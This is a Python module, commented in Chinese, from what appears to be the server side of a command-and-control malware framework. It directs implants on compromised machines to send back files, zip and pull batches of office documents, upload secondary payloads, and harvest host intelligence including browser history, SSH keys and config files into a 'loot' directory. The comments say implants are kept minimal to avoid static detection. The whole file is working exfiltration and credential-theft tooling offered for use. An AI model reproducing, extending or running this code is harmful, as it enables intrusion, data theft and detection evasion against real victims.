# -*- coding: utf-8 -*-
"""服务端文件传输与情报回收。

解决什么问题
    植入体侧的 upload / download 是「原语」，它们只会把字节塞进任务输出
    或从参数里取字节。操作员真正想要的是「把目标机上的这个文件拿到我本地
    loot 目录」「把这个目录下所有 .docx 打包拉回来」「把主机情报一次性
    收齐存成 JSON」。这些编排逻辑必须放在服务端，理由有三：

      1. 植入体越简单越不容易被静态检出。把「遍历 / 打包 / 过滤」这类
         逻辑放到服务端，目标机上跑的代码就只剩「读文件 + 发字节」。
      2. 编排会变，植入体不会变。改一次收集范围不用重新投递样本。
      3. 大文件的重组、校验、去重、命名冲突处理，天然属于服务端职责。

任务输出如何还原成文件
    植入体的 download 先 emit 一行 JSON 头：
        {"name": "a.txt", "size": 12345}\\n
    随后按 48KB 分块 emit 原始字节，最后 emit(b"", eof=True)。
    服务端把任务 output 里第一个换行之前当头部解析，之后全部当正文。
    这里必须按「第一个 \\n」切，不能用 splitlines，正文是二进制。
    里面极可能含 0x0A。
"""

import hashlib
import json
import os
import re
import time


class TransferError(Exception):
    pass


# ------------------------------------------------------------------ 内部 --
def _wait_task(srv, tid, timeout=180, poll=0.4):
    """阻塞等待任务结束，返回 (status, output_bytes)。

    对 HTTP / DNS 会话，任务要等植入体下一次轮询才被取走，
    所以超时给得比 TCP 宽松，且轮询间隔不能太短（会白烧 CPU）。
    """
    end = time.time() + timeout
    while time.time() < end:
        # 先只查状态，结束之后再读一次 output。
        #
        # 不能每轮都 get_task()：它会把整个 output BLOB 读出来，一次 50MB 的
        # grab 下载、0.4 秒轮询一次、平均等几十秒，等于把 50MB 反复读上百遍。
        # task_status() 走主键索引只取 status 列，代价可忽略。
        st = srv.store.task_status(tid)
        if st in (2, 3):
            t = srv.store.get_task(tid) or {}
            out = t.get("output") or b""
            if isinstance(out, str):
                out = out.encode("utf-8", "surrogatepass")
            return int(st), bytes(out)
        time.sleep(poll)
    raise TransferError("任务 #%d 超时未返回（%ds）" % (tid, timeout))


def _split_header(blob):
    """把 download 输出拆成 (头部 dict, 正文字节)。"""
    nl = blob.find(b"\n")
    if nl < 0:
        # 没有头部：可能是老版本植入体，整段当正文
        return {}, blob
    head = blob[:nl]
    body = blob[nl + 1:]
    try:
        meta = json.loads(head.decode("utf-8", "replace"))
        if not isinstance(meta, dict):
            return {}, blob
    except Exception:
        return {}, blob
    return meta, body


def _safe_name(name, fallback="loot.bin"):
    """把远端文件名清洗成可安全落盘的本地名。

    只取 basename，去掉 Windows 非法字符与路径分隔符，
    防止植入体返回 ../../ 之类的内容把文件写出 loot 目录。
    """
    name = os.path.basename((name or "").replace("\\", "/")).strip()
    name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", name)
    name = name.strip(". ") or fallback
    return name[:120]


def _unique_path(directory, name):
    """同名文件不覆盖，改成 name_1.ext / name_2.ext。"""
    dst = os.path.join(directory, name)
    if not os.path.exists(dst):
        return dst
    stem, ext = os.path.splitext(name)
    i = 1
    while True:
        cand = os.path.join(directory, "%s_%d%s" % (stem, i, ext))
        if not os.path.exists(cand):
            return cand
        i += 1


# -------------------------------------------------------------- 单文件拉取 --
def fetch_remote(srv, session_id, remote_path, name=None, timeout=180):
    """让会话把 remote_path 的文件回传，落到 loot 目录。

    返回 {"saved": 本地绝对路径, "size": n, "sha256": ..., "remote": ...}
    """
    tid = srv.task(session_id, "download", {"path": remote_path})
    status, blob = _wait_task(srv, tid, timeout=timeout)
    meta, body = _split_header(blob)

    if status != 2:
        # 失败时 output 是错误文本，直接抛出来给操作员看
        raise TransferError("下载失败: %s" % body.decode("utf-8", "replace").strip()[:400])

    if not body and meta.get("size"):
        raise TransferError("下载内容为空（声明 %s 字节）" % meta.get("size"))

    fname = _safe_name(name or meta.get("name") or os.path.basename(remote_path))
    os.makedirs(srv.cfg.loot_dir, exist_ok=True)
    dst = _unique_path(srv.cfg.loot_dir, fname)
    with open(dst, "wb") as fh:
        fh.write(body)

    return {
        "saved": dst,
        "name": os.path.basename(dst),
        "size": len(body),
        "sha256": hashlib.sha256(body).hexdigest(),
        "remote": remote_path,
        "task_id": tid,
    }


# -------------------------------------------------------------- 批量拉取 --
def grab_and_pull(srv, session_id, patterns, root="", max_mb=50, timeout=600):
    """先在目标机上把匹配文件打包成 zip，再把 zip 拉回本地并解压。

    patterns 是分号分隔的 glob，例如 "*.docx;*.xlsx;*.pdf"。
    打包在目标机做，是因为「逐个文件 download」会产生 N 次往返，
    在 HTTP beacon 模式下每个文件都要等一个完整 sleep 周期，慢到不可用。
    """
    args = {"patterns": patterns, "root": root, "max_mb": int(max_mb)}
    tid = srv.task(session_id, "grab", args)
    status, blob = _wait_task(srv, tid, timeout=timeout)
    text = blob.decode("utf-8", "replace").strip()
    if status != 2:
        raise TransferError("打包失败: %s" % text[:400])

    # grab 的输出是 JSON：{"zip": "...", "count": n, "bytes": m}
    try:
        info = json.loads(text.splitlines()[-1])
    except Exception:
        raise TransferError("打包输出无法解析: %s" % text[:400])
    zip_path = info.get("zip")
    if not zip_path:
        raise TransferError("打包结果缺少 zip 路径: %s" % text[:400])

    got = fetch_remote(srv, session_id, zip_path,
                       name=os.path.basename(zip_path), timeout=timeout)
    got["count"] = info.get("count")
    got["packed_bytes"] = info.get("bytes")

    # 顺手解压到同名目录，省掉操作员一步手工操作
    try:
        import zipfile
        outdir = os.path.splitext(got["saved"])[0]
        os.makedirs(outdir, exist_ok=True)
        with zipfile.ZipFile(got["saved"]) as zf:
            for member in zf.namelist():
                # 防 zip slip：成员名里带 .. 的一律丢弃
                target = os.path.normpath(os.path.join(outdir, member))
                if not target.startswith(os.path.normpath(outdir) + os.sep):
                    continue
                zf.extract(member, outdir)
        got["extracted_to"] = outdir
    except Exception as exc:
        got["extract_error"] = str(exc)

    return got


def grab_android(srv, session_id, path, timeout=600):
    """Android 的 grab 直接回传 zip/单文件字节，不落临时 zip 路径。"""
    tid = srv.task(session_id, "grab", {"path": path})
    status, blob = _wait_task(srv, tid, timeout=timeout)
    if status != 2:
        raise TransferError("打包失败: %s" % blob.decode("utf-8", "replace").strip()[:400])
    meta, body = _split_header(blob)
    base = os.path.basename((path or "").rstrip("/\\")) or "android_grab"
    fname = _safe_name(base)
    count = 1
    is_zip = len(body) >= 4 and body[:4] == b"PK\x03\x04"
    if is_zip:
        fname = _safe_name(base + ".zip")
        try:
            import io
            import zipfile
            with zipfile.ZipFile(io.BytesIO(body)) as zf:
                count = len(zf.namelist())
        except Exception:
            pass
    elif meta.get("name"):
        fname = _safe_name(meta.get("name"))
    os.makedirs(srv.cfg.loot_dir, exist_ok=True)
    dst = _unique_path(srv.cfg.loot_dir, fname)
    with open(dst, "wb") as fh:
        fh.write(body)
    got = {"saved": dst, "name": os.path.basename(dst), "size": len(body),
           "sha256": hashlib.sha256(body).hexdigest(), "remote": path,
           "task_id": tid, "count": count}
    if is_zip:
        try:
            import zipfile
            outdir = os.path.splitext(dst)[0]
            os.makedirs(outdir, exist_ok=True)
            with zipfile.ZipFile(dst) as zf:
                for member in zf.namelist():
                    target = os.path.normpath(os.path.join(outdir, member))
                    if not target.startswith(os.path.normpath(outdir) + os.sep):
                        continue
                    zf.extract(member, outdir)
            got["extracted_to"] = outdir
        except Exception as exc:
            got["extract_error"] = str(exc)
    return got


# -------------------------------------------------------------- 本地推送 --
def push_local(srv, session_id, local_path, remote_path, timeout=180):
    """把本地文件写到目标机。适合投递工具、脚本、二次载荷。"""
    if not os.path.exists(local_path):
        raise TransferError("本地文件不存在: %s" % local_path)
    with open(local_path, "rb") as fh:
        data = fh.read()
    if len(data) > 8 * 1024 * 1024:
        raise TransferError("单次上传上限 8MB（当前 %.1fMB），"
                            "大文件请先压缩或用 download 反向拉取"
                            % (len(data) / 1048576.0))
    tid = srv.task(session_id, "upload",
                   {"path": remote_path, "data": data})
    status, blob = _wait_task(srv, tid, timeout=timeout)
    text = blob.decode("utf-8", "replace").strip()
    if status != 2:
        raise TransferError("上传失败: %s" % text[:400])
    return {"remote": remote_path, "size": len(data), "result": text, "task_id": tid}


# -------------------------------------------------------------- 情报收集 --
def collect_report(srv, session_id, scope="all", timeout=600, save=True):
    """触发 collect 能力包，把主机情报收成一份 JSON。

    scope:
        basic   主机 / 用户 / 网络 / 进程
        all     再加 软件清单 / 自启动 / 服务 / USB 历史 / 最近文档
        creds   再加 浏览器历史 / SSH 密钥 / 配置文件
    """
    tid = srv.task(session_id, "collect", {"scope": scope})
    status, blob = _wait_task(srv, tid, timeout=timeout)
    text = blob.decode("utf-8", "replace").strip()
    if status != 2:
        raise TransferError(
            "收集失败: %s\n"
            "（若提示「未知命令: collect」，先下发能力包: "
            "python -m yitian.server.cli extend %s collect）" % (text[:400], session_id))

    report = None
    try:
        report = json.loads(text)
    except Exception:
        # 输出被日志污染时，尝试从第一个 { 到最后一个 } 之间截取
        i, j = text.find("{"), text.rfind("}")
        if 0 <= i < j:
            try:
                report = json.loads(text[i:j + 1])
            except Exception:
                report = None

    result = {"task_id": tid, "scope": scope, "parsed": report is not None}
    if save:
        os.makedirs(srv.cfg.loot_dir, exist_ok=True)
        stamp = time.strftime("%Y%m%d_%H%M%S")
        dst = _unique_path(srv.cfg.loot_dir, "recon_%s_%s.json" % (session_id[:8], stamp))
        with open(dst, "w", encoding="utf-8") as fh:
            if report is not None:
                json.dump(report, fh, ensure_ascii=False, indent=2)
            else:
                fh.write(text)
        result["saved"] = dst
    result["report"] = report
    result["raw_len"] = len(text)
    return result


# -------------------------------------------------------------- loot 管理 --
def _mtime(fp):
    """取文件/目录的修改时间（秒），取不到就返回 0。

    os.path.getmtime 在三种常见情况下会抛 OSError：文件在 isfile() 判定
    之后、getmtime 之前被删掉（Windows 上杀软隔离、用户手动删、自毁
    流程清理）；路径是断开的符号链接；网络盘断连。裸调用会让整个
    list_loot() 崩掉，控制台「战利品」页直接空白，一条坏文件不该
    拖垮整个列表。
    """
    try:
        return int(os.path.getmtime(fp))
    except OSError:
        return 0


def list_loot(srv):
    """列出 loot 目录下的条目（文件与目录）。"""
    out = []
    if not os.path.isdir(srv.cfg.loot_dir):
        return out
    for name in sorted(os.listdir(srv.cfg.loot_dir)):
        fp = os.path.join(srv.cfg.loot_dir, name)
        try:
            if os.path.isfile(fp):
                # getsize 同样可能抛 OSError（文件刚被删/被锁），
                # 用 0 兜住，条目照常列出，让操作员看到「有个文件但
                # 读不到大小」比整页空白有用。
                try:
                    size = os.path.getsize(fp)
                except OSError:
                    size = 0
                out.append({"name": name, "size": size, "mtime": _mtime(fp)})
            elif os.path.isdir(fp):
                total = 0
                count = 0
                for root, _dirs, files in os.walk(fp):
                    for f in files:
                        try:
                            total += os.path.getsize(os.path.join(root, f))
                            count += 1
                        except OSError:
                            pass
                out.append({"name": name + os.sep, "size": total,
                            "mtime": _mtime(fp), "files": count, "dir": True})
        except OSError:
            # 单条目出错（权限 / 断链）不拖垮整个列表
            continue
    return out


def loot_path(srv, name):
    """把 loot 里的文件名解析成绝对路径，并阻断目录穿越。

    用 realpath 而不是 normpath：loot 目录里若被放了一个指向外部的符号
    链接，normpath 只看字面路径会放行，随后 open() 就跟着链接写到外面。
    realpath 会把链接解析掉，逃出 base 的路径一律拒绝。
    """
    base = os.path.realpath(srv.cfg.loot_dir)
    target = os.path.realpath(os.path.join(base, name))
    if target != base and not target.startswith(base + os.sep):
        raise TransferError("非法路径: %s" % name)
    if not os.path.exists(target):
        raise TransferError("loot 中不存在: %s" % name)
    return target
